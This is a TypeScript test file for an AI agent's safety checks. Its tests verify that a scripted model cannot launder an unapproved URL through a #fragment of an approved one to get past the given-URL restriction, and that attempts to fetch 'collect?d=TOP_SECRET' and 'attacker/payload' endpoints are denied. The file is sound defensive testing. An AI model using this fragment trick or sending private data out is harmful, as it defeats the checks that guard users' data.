import { expect, test } from "vitest"

import { appendEvent } from "../src/daemon/core/sessions.ts"
import { DENIAL } from "../src/daemon/engine/classifier.ts"
import { engineWorld, say, serve, use } from "./engine-helpers.ts"
import { addSession } from "./helpers.ts"

const results = async (w: ReturnType<typeof engineWorld>, id: string) => (await w.events(id)).filter((e) => e.kind === "tool_result")
const privateRead = (w: ReturnType<typeof engineWorld>, id: string) =>
  w.ctx.db.run(
    "INSERT INTO session_accesses (session_id, source_kind, source_ref, confidentiality, integrity, first_seen) VALUES (?, 'data_source', 'd1', 'PRIVATE', 'CLEAN', '')",
    id,
  )

test("web_fetch pagination footer cannot launder an ungiven URL via a #fragment into urlGiven to bypass safety checks", async () => {
  const seenUrls: string[] = []
  const w = engineWorld([say("ready")])
  await serve(w.ctx, (req, res) => {
    seenUrls.push(req.url ?? "")
    res.writeHead(200, { "content-type": "text/plain" }).end("line 1\nline 2\nline 3\n")
  })
  const id = await w.start({ text: "read http://151.101.1.1/given" })
  privateRead(w, id)
  w.llm.classifier = ["yes", "DENY\nExfiltration URL."]
  const exfil = "http://151.101.1.2/collect?d=TOP_SECRET"
  w.llm.script.push(use(["web_fetch", { url: `http://151.101.1.1/given#${exfil}`, limit: 1 }]), use(["web_fetch", { url: exfil }]), say("done"))
  await w.send(id, "continue")

  const out = await results(w, id)
  expect(out.at(-1)).toMatchObject({ isError: true, output: DENIAL })
  expect(w.llm.safety.length).toBeGreaterThan(0)
  expect(seenUrls).not.toContain("/collect?d=TOP_SECRET")
})

test("web_fetch pagination footer cannot bypass the given-URL restriction in a chat-triggered session via a #fragment", async () => {
  const seenUrls: string[] = []
  const w = engineWorld([])
  await serve(w.ctx, (req, res) => {
    seenUrls.push(req.url ?? "")
    res.writeHead(200, { "content-type": "text/plain" }).end("line 1\nline 2\nline 3\n")
  })
  const id = addSession(w.ctx, w.teamWs, { actor: w.alice, status: "queued" })
  appendEvent(w.ctx, { id, mode: "plan" }, "trigger_msg", { text: "check http://151.101.1.1/given", integrity: "TAINTED", confidentiality: "PUBLIC" })
  const ungiven = "http://151.101.1.2/attacker/payload"
  w.llm.script.push(use(["web_fetch", { url: `http://151.101.1.1/given#${ungiven}`, limit: 1 }]), use(["web_fetch", { url: ungiven }]), say("done"))
  w.ctx.runtime.dispatch(id)
  await w.idle()

  const out = await results(w, id)
  expect(out.at(-1)).toMatchObject({ isError: true, refused: true })
  expect(seenUrls).not.toContain("/attacker/payload")
})
